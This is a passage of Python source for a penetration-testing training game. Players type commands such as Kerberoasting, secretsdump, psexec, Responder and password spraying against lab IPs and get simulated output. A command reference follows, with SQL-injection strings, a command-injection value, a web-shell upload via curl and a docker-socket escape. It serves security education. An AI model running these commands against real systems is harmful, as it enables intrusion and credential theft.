    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 111: NFS Export Enumeration" + Style.RESET_ALL)
        print("Your task is to list the NFS exports offered by the host.")
        print(Fore.YELLOW + "Hint: Use showmount to list exports on 192.168.1.111." + Style.RESET_ALL)
        cmd1 = "showmount -e 192.168.1.111"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: /srv/nfs  *  /home  192.168.1.0/24" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 112: SMTP User Enumeration
def host_112():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 112: SMTP User Enumeration" + Style.RESET_ALL)
        print("Your task is to enumerate valid mailbox users over SMTP.")
        print(Fore.YELLOW + "Hint: Run smtp-user-enum with the VRFY method and a user list against 192.168.1.112." + Style.RESET_ALL)
        cmd1 = "smtp-user-enum -M VRFY -U users.txt -t 192.168.1.112"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: 192.168.1.112: root exists  admin exists" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 113: SNMP Community String Guessing
def host_113():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 113: SNMP Community String Guessing" + Style.RESET_ALL)
        print("Your task is to find a valid SNMP community string.")
        print(Fore.YELLOW + "Hint: Use onesixtyone with a community list against 192.168.1.113." + Style.RESET_ALL)
        cmd1 = "onesixtyone -c community.txt 192.168.1.113"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: 192.168.1.113 [public] Linux target" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 114: Directory Brute-Force with Gobuster
def host_114():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 114: Directory Brute-Force with Gobuster" + Style.RESET_ALL)
        print("Your task is to brute-force web directories.")
        print(Fore.YELLOW + "Hint: Run gobuster in dir mode against the site with the common wordlist." + Style.RESET_ALL)
        cmd1 = "gobuster dir -u http://192.168.1.114 -w /usr/share/wordlists/dirb/common.txt"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: /admin (200)  /backup (301)  /uploads (301)" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 115: Virtual Host Fuzzing with ffuf
def host_115():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 115: Virtual Host Fuzzing with ffuf" + Style.RESET_ALL)
        print("Your task is to discover hidden virtual hosts.")
        print(Fore.YELLOW + "Hint: Use ffuf to fuzz the Host header against 192.168.1.115, filtering size 1256." + Style.RESET_ALL)
        cmd1 = "ffuf -w vhosts.txt -u http://192.168.1.115 -H 'Host: FUZZ.target.local' -fs 1256"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: dev  [Status: 200]  admin  [Status: 200]" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 116: Recursive Content Discovery with Feroxbuster
def host_116():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 116: Recursive Content Discovery with Feroxbuster" + Style.RESET_ALL)
        print("Your task is to recursively discover web content.")
        print(Fore.YELLOW + "Hint: Run feroxbuster against the target URL." + Style.RESET_ALL)
        cmd1 = "feroxbuster -u http://192.168.1.116"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: 200 GET /login  301 /dashboard  200 /api/v1" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 117: Fingerprinting with WhatWeb
def host_117():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 117: Fingerprinting with WhatWeb" + Style.RESET_ALL)
        print("Your task is to fingerprint the web technologies in use.")
        print(Fore.YELLOW + "Hint: Run whatweb against 192.168.1.117." + Style.RESET_ALL)
        cmd1 = "whatweb 192.168.1.117"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Apache[2.4.52], PHP[8.1], WordPress[6.1]" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 118: WordPress User Enumeration with WPScan
def host_118():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 118: WordPress User Enumeration with WPScan" + Style.RESET_ALL)
        print("Your task is to enumerate WordPress users.")
        print(Fore.YELLOW + "Hint: Run wpscan with user enumeration against the site." + Style.RESET_ALL)
        cmd1 = "wpscan --url http://192.168.1.118 --enumerate u"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Users found: admin, editor, author" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 119: Password Spraying with CrackMapExec
def host_119():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 119: Password Spraying with CrackMapExec" + Style.RESET_ALL)
        print("Your task is to spray one password across SMB accounts.")
        print(Fore.YELLOW + "Hint: Use crackmapexec smb against 192.168.1.119 with users.txt and the password Winter2024." + Style.RESET_ALL)
        cmd1 = "crackmapexec smb 192.168.1.119 -u users.txt -p Winter2024"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: [+] CORP\\jsmith:Winter2024" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 120: WinRM Shell with Evil-WinRM
def host_120():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 120: WinRM Shell with Evil-WinRM" + Style.RESET_ALL)
        print("Your task is to get an interactive shell over WinRM.")
        print(Fore.YELLOW + "Hint: Connect with evil-winrm to 192.168.1.120 as administrator with the password found earlier." + Style.RESET_ALL)
        cmd1 = "evil-winrm -i 192.168.1.120 -u administrator -p 'P@ssw0rd!'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: *Evil-WinRM* PS C:\\Users\\Administrator\\Documents>" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 121: Kerberos User Enumeration with Kerbrute
def host_121():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 121: Kerberos User Enumeration with Kerbrute" + Style.RESET_ALL)
        print("Your task is to enumerate valid domain accounts over Kerberos.")
        print(Fore.YELLOW + "Hint: Run kerbrute userenum against the domain controller 192.168.1.121 for corp.local." + Style.RESET_ALL)
        cmd1 = "kerbrute userenum -d corp.local --dc 192.168.1.121 users.txt"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: VALID USERNAME: jsmith@corp.local" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 122: AS-REP Roasting
def host_122():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 122: AS-REP Roasting" + Style.RESET_ALL)
        print("Your task is to pull AS-REP hashes for accounts without pre-auth.")
        print(Fore.YELLOW + "Hint: Use impacket-GetNPUsers against corp.local on 192.168.1.122, requesting hashes." + Style.RESET_ALL)
        cmd1 = "impacket-GetNPUsers corp.local/ -dc-ip 192.168.1.122 -usersfile users.txt -no-pass"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: $krb5asrep$23$jsmith@CORP.LOCAL:..." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 123: Kerberoasting Service Tickets
def host_123():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 123: Kerberoasting Service Tickets" + Style.RESET_ALL)
        print("Your task is to request service tickets for SPN accounts.")
        print(Fore.YELLOW + "Hint: Use impacket-GetUserSPNs with credentials against corp.local on 192.168.1.123." + Style.RESET_ALL)
        cmd1 = "impacket-GetUserSPNs corp.local/jsmith:Winter2024 -dc-ip 192.168.1.123 -request"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: $krb5tgs$23$*svc_sql$CORP.LOCAL$..." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 124: Dumping Hashes with secretsdump
def host_124():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 124: Dumping Hashes with secretsdump" + Style.RESET_ALL)
        print("Your task is to dump the domain account hashes remotely.")
        print(Fore.YELLOW + "Hint: Use impacket-secretsdump as administrator against 192.168.1.124." + Style.RESET_ALL)
        cmd1 = "impacket-secretsdump corp.local/administrator:'P@ssw0rd!'@192.168.1.124"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Administrator:500:aad3b...:31d6cfe0d16ae931b73c59d7e0c089c0:::" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 125: Remote Execution with psexec
def host_125():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 125: Remote Execution with psexec" + Style.RESET_ALL)
        print("Your task is to get a SYSTEM shell via psexec.")
        print(Fore.YELLOW + "Hint: Use impacket-psexec as administrator against 192.168.1.125." + Style.RESET_ALL)
        cmd1 = "impacket-psexec corp.local/administrator:'P@ssw0rd!'@192.168.1.125"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: NT AUTHORITY\\SYSTEM  C:\\Windows\\system32>" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 126: LLMNR Poisoning with Responder
def host_126():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 126: LLMNR Poisoning with Responder" + Style.RESET_ALL)
        print("Your task is to capture NetNTLM hashes via LLMNR poisoning.")
        print(Fore.YELLOW + "Hint: Run responder on interface eth0." + Style.RESET_ALL)
        cmd1 = "responder -I eth0"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: [SMB] NTLMv2-SSP Hash captured for CORP\\jsmith" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 127: Collecting AD Data with BloodHound
def host_127():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 127: Collecting AD Data with BloodHound" + Style.RESET_ALL)
        print("Your task is to collect Active Directory relationships.")
        print(Fore.YELLOW + "Hint: Run bloodhound-python with all collection methods for corp.local." + Style.RESET_ALL)
        cmd1 = "bloodhound-python -d corp.local -u jsmith -p Winter2024 -c all -ns 192.168.1.127"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Collected 42 users, 9 groups, 3 computers. JSON written." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 128: Cracking NTLM with Hashcat
def host_128():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 128: Cracking NTLM with Hashcat" + Style.RESET_ALL)
        print("Your task is to crack an NTLM hash.")
        print(Fore.YELLOW + "Hint: Run hashcat in mode 1000 against hash.txt with rockyou." + Style.RESET_ALL)
        cmd1 = "hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: 31d6cfe0...:Password1  Recovered 1/1" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 129: Identifying a Hash
def host_129():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 129: Identifying a Hash" + Style.RESET_ALL)
        print("Your task is to identify the hash type before cracking.")
        print(Fore.YELLOW + "Hint: Run hashid on the hash string." + Style.RESET_ALL)
        cmd1 = "hashid '$6$rounds=5000$abc$def'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Analyzing... SHA-512 Crypt" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 130: Windows Privilege Escalation Enumeration
def host_130():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 130: Windows Privilege Escalation Enumeration" + Style.RESET_ALL)
        print("Your task is to enumerate Windows privesc paths.")
        print(Fore.YELLOW + "Hint: Run winPEAS on the target." + Style.RESET_ALL)
        cmd1 = "winpeas.exe"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: [+] Unquoted service path: C:\\Program Files\\svc\\app.exe" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 131: Linux Privilege Escalation Enumeration
def host_131():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 131: Linux Privilege Escalation Enumeration" + Style.RESET_ALL)
        print("Your task is to enumerate Linux privesc paths.")
        print(Fore.YELLOW + "Hint: Run linPEAS on the target." + Style.RESET_ALL)
        cmd1 = "./linpeas.sh"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: [+] Writable /etc/passwd  [+] SUID: /usr/bin/find" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 132: Finding Hidden Cron Jobs with pspy
def host_132():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 132: Finding Hidden Cron Jobs with pspy" + Style.RESET_ALL)
        print("Your task is to watch for scheduled processes without root.")
        print(Fore.YELLOW + "Hint: Run pspy64 to monitor processes." + Style.RESET_ALL)
        cmd1 = "./pspy64"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: CMD: UID=0  /bin/bash /opt/backup.sh (runs every minute)" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 133: Finding SUID Binaries
def host_133():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 133: Finding SUID Binaries" + Style.RESET_ALL)
        print("Your task is to find SUID binaries for privilege escalation.")
        print(Fore.YELLOW + "Hint: Search the whole filesystem for SUID files, discarding errors." + Style.RESET_ALL)
        cmd1 = "find / -perm -4000 -type f 2>/dev/null"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: /usr/bin/find  /usr/bin/vim.basic  /usr/bin/base64" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 134: Enumerating Linux Capabilities
def host_134():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 134: Enumerating Linux Capabilities" + Style.RESET_ALL)
        print("Your task is to list files with special capabilities.")
        print(Fore.YELLOW + "Hint: Recursively list capabilities from the root directory." + Style.RESET_ALL)
        cmd1 = "getcap -r / 2>/dev/null"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: /usr/bin/python3.10 = cap_setuid+ep" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 135: Pivoting with a Chisel Reverse Tunnel
def host_135():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 135: Pivoting with a Chisel Reverse Tunnel" + Style.RESET_ALL)
        print("Your task is to pivot into the internal network with chisel.")
        print(Fore.YELLOW + "Hint: Run the chisel client connecting back to 192.168.1.50 server, reverse SOCKS." + Style.RESET_ALL)
        cmd1 = "chisel client 192.168.1.50:8080 R:socks"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Connected. Reverse SOCKS proxy established on 127.0.0.1:1080" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 136: Routing Tools through Proxychains
def host_136():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 136: Routing Tools through Proxychains" + Style.RESET_ALL)
        print("Your task is to run a scan through your SOCKS pivot.")
        print(Fore.YELLOW + "Hint: Prefix an nmap connect scan of 10.10.10.5 with proxychains." + Style.RESET_ALL)
        cmd1 = "proxychains nmap -sT -Pn 10.10.10.5"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: 10.10.10.5  22/tcp open  80/tcp open (via proxy)" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 137: Port Forwarding with socat
def host_137():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 137: Port Forwarding with socat" + Style.RESET_ALL)
        print("Your task is to forward a local port to an internal service.")
        print(Fore.YELLOW + "Hint: Use socat to forward local 8080 to 10.10.10.5:80." + Style.RESET_ALL)
        cmd1 = "socat TCP-LISTEN:8080,fork TCP:10.10.10.5:80"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Listening on 8080, forwarding to 10.10.10.5:80" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 138: Transferring Files with a Python Web Server
def host_138():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 138: Transferring Files with a Python Web Server" + Style.RESET_ALL)
        print("Your task is to host your tools over HTTP for the target to pull.")
        print(Fore.YELLOW + "Hint: Start a simple HTTP server on port 80 in the current directory." + Style.RESET_ALL)
        cmd1 = "python3 -m http.server 80"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Serving HTTP on 0.0.0.0 port 80 ..." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 139: Downloading Tools on Windows with certutil
def host_139():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 139: Downloading Tools on Windows with certutil" + Style.RESET_ALL)
        print("Your task is to pull a file onto a Windows target from your web server.")
        print(Fore.YELLOW + "Hint: Use certutil to download winpeas.exe from http://192.168.1.50/winpeas.exe." + Style.RESET_ALL)
        cmd1 = "certutil -urlcache -f http://192.168.1.50/winpeas.exe winpeas.exe"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: CertUtil: -URLCache command completed successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 140: Hosting a Share with impacket-smbserver
def host_140():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 140: Hosting a Share with impacket-smbserver" + Style.RESET_ALL)
        print("Your task is to stand up an SMB share for file transfer.")
        print(Fore.YELLOW + "Hint: Run impacket-smbserver sharing the name share from the current directory, SMB2 enabled." + Style.RESET_ALL)
        cmd1 = "impacket-smbserver share . -smb2support"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: [*] Config file parsed. Listening on 0.0.0.0:445" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 141: Preparing a ZIP Hash for Cracking
def host_141():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 141: Preparing a ZIP Hash for Cracking" + Style.RESET_ALL)
        print("Your task is to extract a crackable hash from a password-protected ZIP.")
        print(Fore.YELLOW + "Hint: Run zip2john on secret.zip and save it to zip.hash." + Style.RESET_ALL)
        cmd1 = "zip2john secret.zip > zip.hash"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: secret.zip/flag.txt:$zip2$*0*..." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 142: Querying MSSQL with impacket
def host_142():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 142: Querying MSSQL with impacket" + Style.RESET_ALL)
        print("Your task is to connect to the MSSQL service and run queries.")
        print(Fore.YELLOW + "Hint: Use impacket-mssqlclient as sa with Windows auth against 192.168.1.142." + Style.RESET_ALL)
        cmd1 = "impacket-mssqlclient sa:'Password1'@192.168.1.142 -windows-auth"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: SQL> (Microsoft SQL Server shell)" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 143: Generating a Wordlist from a Website with CeWL
def host_143():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 143: Generating a Wordlist from a Website with CeWL" + Style.RESET_ALL)
        print("Your task is to build a custom wordlist from the target site.")
        print(Fore.YELLOW + "Hint: Run cewl against the site to depth 2, saving to wordlist.txt." + Style.RESET_ALL)
        cmd1 = "cewl -d 2 -w wordlist.txt http://192.168.1.143"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Wordlist written: 318 unique words." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 144: RDP Access with xfreerdp
def host_144():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 144: RDP Access with xfreerdp" + Style.RESET_ALL)
        print("Your task is to log into the host over RDP.")
        print(Fore.YELLOW + "Hint: Connect with xfreerdp to 192.168.1.144 as administrator with the recovered password." + Style.RESET_ALL)
        cmd1 = "xfreerdp /u:administrator /p:'P@ssw0rd!' /v:192.168.1.144"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Connected. Remote desktop session established." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

FIELD_MANUAL = {
    " OR 1=1": ("Security tool used in this mission. Tap other missions to see it in context.", "' OR '1'='1"),
    "'": ("Security tool used in this mission. Tap other missions to see it in context.", "' UNION SELECT null, database() -- "),
    "--dbs": ("Security tool used in this mission. Tap other missions to see it in context.", "--dbs"),
    "--show": ("Security tool used in this mission. Tap other missions to see it in context.", "--show"),
    "./exploit": ("Security tool used in this mission. Tap other missions to see it in context.", "./exploit"),
    "./linpeas.sh": ("Enumerates Linux privilege-escalation opportunities.", "./linpeas.sh"),
    "./pspy64": ("Watches running processes and cron jobs without root.", "./pspy64"),
    "1": ("Security tool used in this mission. Tap other missions to see it in context.", "1"),
    "192.168.1.21;": ("Security tool used in this mission. Tap other missions to see it in context.", "192.168.1.21; ls"),
    "2": ("Security tool used in this mission. Tap other missions to see it in context.", "2"),
    "3": ("Security tool used in this mission. Tap other missions to see it in context.", "3"),
    "aircrack-ng": ("Cracks captured WEP/WPA handshakes against a wordlist.", "aircrack-ng -w wordlist.txt -b SSID capture.cap"),
    "airodump-ng": ("Captures 802.11 frames and WPA handshakes.", "airodump-ng wlan0"),
    "arpspoof": ("Sends forged ARP replies for man-in-the-middle positioning.", "arpspoof -i eth0 -t 192.168.1.1 192.168.1.37"),
    "aws": ("AWS CLI; 's3 ls' lists bucket contents.", "aws s3 ls s3://target-bucket"),
    "beef-xss": ("Browser Exploitation Framework for client-side testing.", "beef-xss"),
    "beroot": ("Scans for privilege-escalation paths.", "beroot"),
    "bloodhound-python": ("Collects Active Directory relationships for BloodHound analysis.", "bloodhound-python -d corp.local -u jsmith -p Winter2024 -c all -ns 192.168.1.127"),
    "burpsuite": ("Intercepting web proxy for inspecting and tampering with HTTP requests.", "burpsuite"),
    "cat": ("Prints file contents.", "cat /secret/secret.txt"),
    "certutil": ("Windows built-in; -urlcache can download a file to disk.", "certutil -urlcache -f http://192.168.1.50/winpeas.exe winpeas.exe"),
    "cewl": ("Builds a wordlist by spidering a website.", "cewl -d 2 -w wordlist.txt http://192.168.1.143"),
    "checkra1n": ("iOS jailbreak tool.", "checkra1n -c"),
    "chisel": ("TCP/UDP tunnel over HTTP, used to pivot and proxy through a host.", "chisel client 192.168.1.50:8080 R:socks"),
    "cp": ("Copies files.", "cp evil.dll /path/to/app/"),
    "crackmapexec": ("Swiss-army knife for AD: SMB/WinRM auth checks and password spraying.", "crackmapexec smb 192.168.1.119 -u users.txt -p Winter2024"),
    "curl": ("HTTP client used to send crafted requests, headers and payloads.", "curl -F 'file=@web-shell.php' http://192.168.1.10/upload.php"),
    "dig": ("DNS lookup tool. 'axfr' attempts a zone transfer; @server targets a specific name server.", "dig axfr example.com @ns1.example.com"),
    "dirb": ("Classic web directory brute-forcer using a wordlist.", "dirb http://192.168.1.45/"),
    "dnsenum": ("Enumerates DNS info for a domain: records, subdomains and transfers.", "dnsenum example.com"),
    "dnsmasq": ("Lightweight DNS/DHCP server, usable for DNS-rebinding setups.", "dnsmasq --address=/target/192.168.1.87"),
    "dnsrecon": ("DNS reconnaissance: records, brute force and zone transfers. -d sets the domain.", "dnsrecon -d 192.168.1.3"),
    "docker": ("Container CLI; a mounted docker socket can be abused to reach the host.", "docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it alpine chroot /mnt"),
    "Edit": ("Security tool used in this mission. Tap other missions to see it in context.", "Edit cookie 'auth' to 'admin'"),
    "enum4linux-ng": ("Enumerates Windows/Samba hosts over SMB: users, shares, groups. -A does everything.", "enum4linux-ng -A 192.168.1.107"),
    "ettercap": ("Man-in-the-middle suite for LAN traffic.", "ettercap -T -i eth0 -M arp:remote /192.168.1.73//"),
    "evil-winrm": ("Interactive shell over WinRM for Windows hosts. -i host -u user -p pass.", "evil-winrm -i 192.168.1.120 -u administrator -p 'P@ssw0rd!'"),
    "eyewitness": ("Takes screenshots of web services from a list so you can triage them fast.", "eyewitness --web target.txt"),
    "fcrackzip": ("Brute-forces or dictionary-attacks ZIP passwords.", "fcrackzip -u -D -p 'rockyou.txt' secret.zip"),
    "feroxbuster": ("Recursive content-discovery scanner for web servers.", "feroxbuster -u http://192.168.1.116"),
    "ffuf": ("Fast web fuzzer. FUZZ marks the injection point; -fs filters by response size.", "ffuf -w vhosts.txt -u http://192.168.1.115 -H 'Host: FUZZ.target.local' -fs 1256"),
    "find": ("Filesystem search. 'find / -perm -4000' locates SUID binaries.", "find / -name '*.conf' 2>/dev/null"),
    "gcc": ("C compiler, used to build local exploit code.", "gcc -o exploit exploit.c"),
    "getcap": ("Lists files with Linux capabilities set. -r recurses.", "getcap -r / 2>/dev/null"),
    "GetUserSPNs.py": ("Impacket Kerberoasting script: requests crackable service tickets.", "GetUserSPNs.py DOMAIN/username -request"),
    "ghidra": ("Reverse-engineering suite for binaries.", "ghidra"),
    "gobuster": ("Brute-forces web content. 'dir' mode with -u URL and -w wordlist.", "gobuster dir -u http://192.168.1.96 -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt"),
    "hashcat": ("GPU password cracker. -m sets the hash mode (1000 = NTLM).", "hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt"),
    "hashid": ("Identifies a hash's likely type before cracking.", "hashid '$6$rounds=5000$abc$def'"),
    "hydra": ("Online login brute-forcer across many protocols. -l user, -P wordlist.", "hydra -l root -P wordlist.txt 192.168.1.2 ssh"),
    "ifconfig": ("Shows and configures network interfaces.", "ifconfig"),
